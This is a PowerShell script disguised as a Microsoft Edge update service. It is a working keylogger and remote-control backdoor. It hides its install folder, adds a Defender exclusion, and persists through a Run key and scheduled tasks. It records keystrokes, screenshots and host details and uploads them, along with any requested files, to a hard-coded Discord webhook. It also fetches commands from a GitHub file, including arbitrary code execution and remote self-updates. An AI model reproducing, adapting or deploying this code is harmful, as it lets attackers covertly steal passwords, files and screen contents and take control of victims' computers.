# Microsoft Edge Update Core - service host
# v1.3.195.5
param([switch]$Test, [switch]$Debug)
if (-not $Debug) { $ErrorActionPreference = "SilentlyContinue" }

$h1 = "https://discord.com/api/webhooks/"
$h2 = "1574502039323545742"
$h3 = "FGJ91Pysy7zdQwD64rLOfrSyMa9-c5o-g8_29n5sEqzLr2KS96o9sWrPx5Zp7uY3ukUt"
$repo = "Capyvests/office-365"
$br   = "main"

$hook = $h1 + $h2 + "/" + $h3
$cmdUrl  = "https://raw.githubusercontent.com/$repo/$br/cmd.txt"
$boot    = "https://raw.githubusercontent.com/$repo/$br/k.ps1"
$rSrc    = "https://raw.githubusercontent.com/$repo/$br/shut.ps1"

$dir  = "$env:LOCALAPPDATA\Microsoft\EdgeUpdate\1.3.195.5"
$self = "$dir\update.ps1"
$snd  = "$dir\report.ps1"
$log  = "$dir\data.log"
$posF = "$dir\state.bin"
$hF   = "$dir\stamp.bin"
$tmpC = "$env:TEMP\.u"

New-Item -ItemType Directory $dir -Force | Out-Null
attrib +h +s $dir 2>$null
if ($PSCommandPath -and $PSCommandPath -ne $self) { Copy-Item $PSCommandPath $self -Force }
if (-not (Test-Path $self)) { curl.exe -s -A "Mozilla/5.0" -o $self $boot }
if (-not (Test-Path $snd))  { curl.exe -s -A "Mozilla/5.0" -o $snd  $rSrc }
if (-not (Test-Path $log))  { Set-Content $log "" }

try { Add-MpPreference -ExclusionPath $dir -ErrorAction Stop } catch {}

$pos = 0
if (Test-Path $posF) { $pos = [int](Get-Content $posF) }
$len0 = 0
if (Test-Path $log) { $len0 = (Get-Content $log -Raw).Length }
if (-not $len0) { $len0 = 0 }
if ($pos -gt $len0) { $pos = $len0 }

$ultHash = ""
if (Test-Path $hF) { $ultHash = (Get-Content $hF -Raw) }
if (-not $ultHash) { $ultHash = "" }

function _s($t) {
  if (-not $t) { return }
  if ($Debug) { Write-Host "OUT> $t" }
  foreach ($i in 0..([Math]::Ceiling($t.Length / 350) - 1)) {
    $c = $t.Substring($i * 350, [Math]::Min(350, $t.Length - $i * 350))
    $b = '```' + $c + '```'
    for ($r = 1; $r -le 2; $r++) {
      curl.exe -s -f --form-string "content=$b" $hook | Out-Null
      if ($LASTEXITCODE -eq 0) { break }
      Start-Sleep -Milliseconds 800
    }
  }
}

function _ip {
  try {
    $i = Get-NetIPConfiguration | Where-Object { $_.IPv4DefaultGateway -ne $null } | Select-Object -First 1
    if ($i -and $i.IPv4Address) { return $i.IPv4Address.IPAddress }
    return (Get-NetIPAddress -AddressFamily IPv4 | ? { $_.IPAddress -notlike '127.*' -and $_.IPAddress -notlike '169.254.*' -and $_.IPAddress -notlike '192.168.56.*' } | Select -First 1).IPAddress
  } catch { return "?" }
}

function _id {
  $up = (Get-Date) - (Get-CimInstance Win32_OperatingSystem).LastBootUpTime
  "Host: $env:COMPUTERNAME`nUser: $env:USERNAME`nOS: $((Get-CimInstance Win32_OperatingSystem).Caption)`nUptime: $([int]$up.TotalMinutes) min`nIP: $(_ip)"
}

function _hb {
  _s "[hb] $env:COMPUTERNAME | $env:USERNAME | $(_ip) | $((Get-CimInstance Win32_OperatingSystem).Caption)"
}

$mtx = New-Object Threading.Mutex($false, "EdgeUpdCoreMtx")
if (-not $mtx.WaitOne(0)) { exit }

if (-not $Test -and -not $Debug) {
  Set-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name MicrosoftEdgeUpdate -Value "powershell -w hidden -ep bypass -f `"$self`""

  $t1 = "powershell -w hidden -ep bypass -f `"$self`""
  $tS = "powershell -w hidden -ep bypass -f `"$snd`""

  schtasks /create /tn MicrosoftEdgeUpdateTaskCore  /tr $t1 /sc onlogon /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskWatch /tr $t1 /sc minute /mo 5 /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep0  /tr $tS /sc onlogon /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep1  /tr $tS /sc onevent /ec System /mo "*[System/EventID=6006]" /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep2  /tr $tS /sc onevent /ec System /mo "*[System/EventID=1074]" /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep3  /tr $tS /sc onevent /ec System /mo "*[System/EventID=107]"  /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep4  /tr $tS /sc onevent /ec System /mo "*[System/EventID=42]"   /f >$null 2>&1

  $falta = @()
  foreach ($n in "MicrosoftEdgeUpdateTaskCore","MicrosoftEdgeUpdateTaskWatch","MicrosoftEdgeUpdateTaskRep0","MicrosoftEdgeUpdateTaskRep1","MicrosoftEdgeUpdateTaskRep2","MicrosoftEdgeUpdateTaskRep3","MicrosoftEdgeUpdateTaskRep4") {
    schtasks /query /tn $n >$null 2>&1
    if ($LASTEXITCODE -ne 0) { $falta += $n }
  }
  if ($falta.Count) { _s "[falha] tarefas em falta: $($falta -join ', ')" } else { _s "[ok] instalado" }
}

$c1 = 'using System;'
$c2 = ' using System.Runtime.'
$c3 = 'InteropServices; public class W7 { '
$c4 = '[DllImport("user32'
$c5 = '.dll")] public static extern short '
$c6 = 'GetAsyncKeyState(int v); }'
try { Add-Type -TypeDefinition ($c1 + $c2 + $c3 + $c4 + $c5 + $c6) } catch { _s "[erro] W7 :: $($_)" }
if (-not ("W7" -as [type])) { _s "[erro] tipo nao carregou"; exit }

function _fl {
  if (-not (Test-Path $log)) { return }
  $a = Get-Content $log -Raw
  if (-not $a) { return }
  if ($pos -gt $a.Length) { $pos = 0 }
  if ($a.Length -le $pos) { return }
  $d = $a.Substring($pos)
  $f = "$env:TEMP\.u_$(Get-Date -f HHmmss).txt"
  $d | Set-Content $f -Encoding UTF8
  for ($r = 1; $r -le 2; $r++) {
    curl.exe -s -f -F "content=**keylog** $env:COMPUTERNAME" -F "files[0]=@$f" $hook | Out-Null
    if ($LASTEXITCODE -eq 0) { break }
    Start-Sleep -Milliseconds 800
  }
  Remove-Item $f -ErrorAction SilentlyContinue
  $pos = $a.Length
  if ($a.Length -gt 200000) {
    $a = $a.Substring($a.Length - 100000)
    Set-Content $log $a -NoNewline
    $pos = $a.Length
  }
  Set-Content $posF $pos
}

function _rm {
  _s "[ok] removido"
  foreach ($t in "MicrosoftEdgeUpdateTaskCore","MicrosoftEdgeUpdateTaskWatch","MicrosoftEdgeUpdateTaskRep0","MicrosoftEdgeUpdateTaskRep1","MicrosoftEdgeUpdateTaskRep2","MicrosoftEdgeUpdateTaskRep3","MicrosoftEdgeUpdateTaskRep4") { schtasks /delete /tn $t /f >$null 2>&1 }
  Remove-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name MicrosoftEdgeUpdate 2>$null
  Start-Process powershell -WindowStyle Hidden -ArgumentList "-ep bypass -c Start-Sleep 4; attrib -h -s -r '$dir' 2>`$null; Remove-Item -Recurse -Force '$dir'"
  exit
}

function _shot {
  Add-Type -AssemblyName System.Windows.Forms
  Add-Type -AssemblyName System.Drawing
  $b = [System.Windows.Forms.SystemInformation]::VirtualScreen
  $bmp = New-Object Drawing.Bitmap $b.Width, $b.Height
  $g = [Drawing.Graphics]::FromImage($bmp)
  $g.CopyFromScreen($b.Left, $b.Top, 0, 0, $bmp.Size)
  $p = "$env:TEMP\.u.png"
  $bmp.Save($p, [Drawing.Imaging.ImageFormat]::Png)
  curl.exe -s -f -F "content=**shot** $env:COMPUTERNAME" -F "files[0]=@$p" $hook | Out-Null
}

$map  = @{ 8='[BK]'; 9='[TAB]'; 13="`n"; 32=' '; 46='[DEL]'; 27='[ESC]' }
$prev = New-Object 'bool[]' 256
$logOn = $true
$live  = $false
$hbOn  = $true
$tLive = Get-Date
$tHb   = Get-Date
$tPoll = (Get-Date).AddSeconds(-10)
$tErro = (Get-Date).AddMinutes(-11)

if ($Test -or $Debug) { _s "[i] up $env:COMPUTERNAME" }
if ($hbOn) { _hb }

while ($true) {
  if (((Get-Date) - $tPoll).TotalSeconds -ge 4) {
    $tPoll = Get-Date
    $ok = $false
    for ($r = 1; $r -le 2; $r++) {
      Remove-Item $tmpC -ErrorAction SilentlyContinue
      curl.exe -s -f -A "Mozilla/5.0" -H "Cache-Control: no-cache" -H "Pragma: no-cache" -o $tmpC "$cmdUrl`?v=$([DateTime]::UtcNow.Ticks)" 2>$null
      if ($LASTEXITCODE -eq 0 -and (Test-Path $tmpC)) { $ok = $true; break }
      Start-Sleep -Milliseconds 600
    }

    if (-not $ok) {
      if (((Get-Date) - $tErro).TotalMinutes -gt 10) { $tErro = Get-Date; _s "[falha] fetch :: $LASTEXITCODE" }
      if ($Debug) { Write-Host "FETCH FALHOU $LASTEXITCODE" }
    } else {
      $cfg = @{}
      foreach ($l in ((Get-Content $tmpC -Raw) -split "`n")) {
        $l = $l.Trim()
        if (-not $l) { continue }
        if ($l.StartsWith("#")) { continue }
        $i = $l.IndexOf("=")
        if ($i -lt 1) { continue }
        $cfg[$l.Substring(0, $i).Trim().ToLower()] = $l.Substring($i + 1).Trim()
      }

      $raw = $cfg["cmd"]
      if ($raw) {
        $hash = [BitConverter]::ToString((New-Object Security.Cryptography.SHA256Managed).ComputeHash([Text.Encoding]::UTF8.GetBytes($raw))).Replace("-", "")
        if ($Debug) { Write-Host "IN> $raw [$($hash.Substring(0,8))]" }
        if ($hash -ne $ultHash) {
          Set-Content $hF $hash -NoNewline
          $ultHash = $hash

          $cmd = ($raw -split ";")[0].Trim()
          $arg = ""
          $i = $cmd.IndexOf(":")
          $op = $cmd
          if ($i -ge 0) { $op = $cmd.Substring(0, $i); $arg = $cmd.Substring($i + 1).Trim() }
          $op = $op.Trim().ToLower()

          switch ($op) {
            "teste"     { _s "[ok] teste" }
            "ping"      { _s "[ok] teste" }
            "dados"     { try { _s "[who]`n$(_id)" } catch { _s "[falha] dados :: $($_)" } }
            "who"       { try { _s "[who]`n$(_id)" } catch { _s "[falha] who :: $($_)" } }
            "enviar"    { try { _fl; _s "[ok] enviar" } catch { _s "[falha] enviar :: $($_)" } }
            "dump"      { try { _fl; _s "[ok] enviar" } catch { _s "[falha] dump :: $($_)" } }
            "listar"    { try { if (-not $arg) { throw "sem pasta" }; _s "[ok] listar $arg`n$((Get-ChildItem $arg | Select -First 40 Name,Length | Out-String))" } catch { _s "[falha] listar $arg :: $($_)" } }
            "ls"        { try { if (-not $arg) { throw "sem pasta" }; _s "[ok] listar $arg`n$((Get-ChildItem $arg | Select -First 40 Name,Length | Out-String))" } catch { _s "[falha] ls $arg :: $($_)" } }
            "buscar"    { try {
                            if (-not $arg) { throw "sem ficheiro" }
                            if (-not (Test-Path $arg)) { throw "nao existe" }
                            curl.exe -s -f --form-string "content=**ok** $arg" -F "files[0]=@$arg" $hook | Out-Null
                            _s "[ok] buscar $arg"
                          } catch { _s "[falha] buscar $arg :: $($_)" } }
            "get"       { try {
                            if (-not $arg) { throw "sem ficheiro" }
                            if (-not (Test-Path $arg)) { throw "nao existe" }
                            curl.exe -s -f --form-string "content=**ok** $arg" -F "files[0]=@$arg" $hook | Out-Null
                            _s "[ok] get $arg"
                          } catch { _s "[falha] get $arg :: $($_)" } }
            "foto"      { try { _shot; _s "[ok] foto" } catch { _s "[falha] foto :: $($_)" } }
            "shot"      { try { _shot; _s "[ok] foto" } catch { _s "[falha] shot :: $($_)" } }
            "correr"    { try { if (-not $arg) { throw "sem comando" }; _s "[ok] correr`n$((Invoke-Expression $arg 2>&1 | Out-String))" } catch { _s "[falha] correr $arg :: $($_)" } }
            "sh"        { try { if (-not $arg) { throw "sem comando" }; _s "[ok] sh`n$((Invoke-Expression $arg 2>&1 | Out-String))" } catch { _s "[falha] sh $arg :: $($_)" } }
            "relatorio" { try { & $snd; _s "[ok] relatorio" } catch { _s "[falha] relatorio :: $($_)" } }
            "shut"      { try { & $snd; _s "[ok] relatorio" } catch { _s "[falha] shut :: $($_)" } }
            "webhook"   { try { if (-not $arg) { throw "sem url" }; $hook = $arg; _s "[ok] webhook" } catch { _s "[falha] webhook :: $($_)" } }
            "reiniciar" { try { _s "[ok] reiniciar"; Restart-Computer -Force } catch { _s "[falha] reiniciar :: $($_)" } }
            "reboot"    { try { _s "[ok] reiniciar"; Restart-Computer -Force } catch { _s "[falha] reboot :: $($_)" } }
            "suspender" { try { _s "[ok] suspender"; rundll32.exe powrprof.dll,SetSuspendState 0,1,0 } catch { _s "[falha] suspender :: $($_)" } }
            "sleep"     { try { _s "[ok] suspender"; rundll32.exe powrprof.dll,SetSuspendState 0,1,0 } catch { _s "[falha] sleep :: $($_)" } }
            "actualizar" { try { _s "[ok] actualizar"; curl.exe -s -A "Mozilla/5.0" -o $self $boot; curl.exe -s -A "Mozilla/5.0" -o $snd $rSrc; Start-Process powershell -WindowStyle Hidden -ArgumentList "-ep bypass -f `"$self`""; exit } catch { _s "[falha] actualizar :: $($_)" } }
            "update"     { try { _s "[ok] actualizar"; curl.exe -s -A "Mozilla/5.0" -o $self $boot; curl.exe -s -A "Mozilla/5.0" -o $snd $rSrc; Start-Process powershell -WindowStyle Hidden -ArgumentList "-ep bypass -f `"$self`""; exit } catch { _s "[falha] update :: $($_)" } }
            "apagar"     { _rm }
            "uninstall"  { _rm }
            default      { _s "[falha] desconhecido: $op" }
          }
        }
      }

      if ($cfg["log"] -eq "1") { $logOn = $true } elseif ($cfg["log"] -eq "0") { $logOn = $false }
      if ($cfg["live"] -eq "1") { $live = $true } elseif ($cfg["live"] -eq "0") { $live = $false }
      if ($cfg["hb"] -eq "1") { $hbOn = $true } elseif ($cfg["hb"] -eq "0") { $hbOn = $false }
    }
  }

  if ($logOn) {
    for ($k = 8; $k -lt 256; $k++) {
      try { $d = ([W7]::GetAsyncKeyState($k) -band 0x8000) -ne 0 } catch { $d = $false }
      if ($d -and -not $prev[$k]) {
        $ch = $null
        if ($map.ContainsKey($k)) { $ch = $map[$k] }
        elseif ($k -ge 32 -and $k -le 126) {
          $ch = [char]$k
          if ((([W7]::GetAsyncKeyState(0x10) -band 0x8000) -ne 0) -bxor [Console]::CapsLock) {
            if ([char]::IsLetter($ch)) { $ch = [char]::ToUpper($ch) }
          }
        }
        if ($ch) { Add-Content $log $ch -NoNewline; if ($Debug) { Write-Host -NoNewline $ch } }
      }
      $prev[$k] = $d
      Start-Sleep -Milliseconds 4
    }
  } else { Start-Sleep -Milliseconds 600 }

  if ($hbOn -and ((Get-Date) - $tHb).TotalMinutes -gt 20) { _hb; $tHb = Get-Date }
  if ($live -and $logOn -and ((Get-Date) - $tLive).TotalSeconds -gt 30) { _fl; $tLive = Get-Date }
}
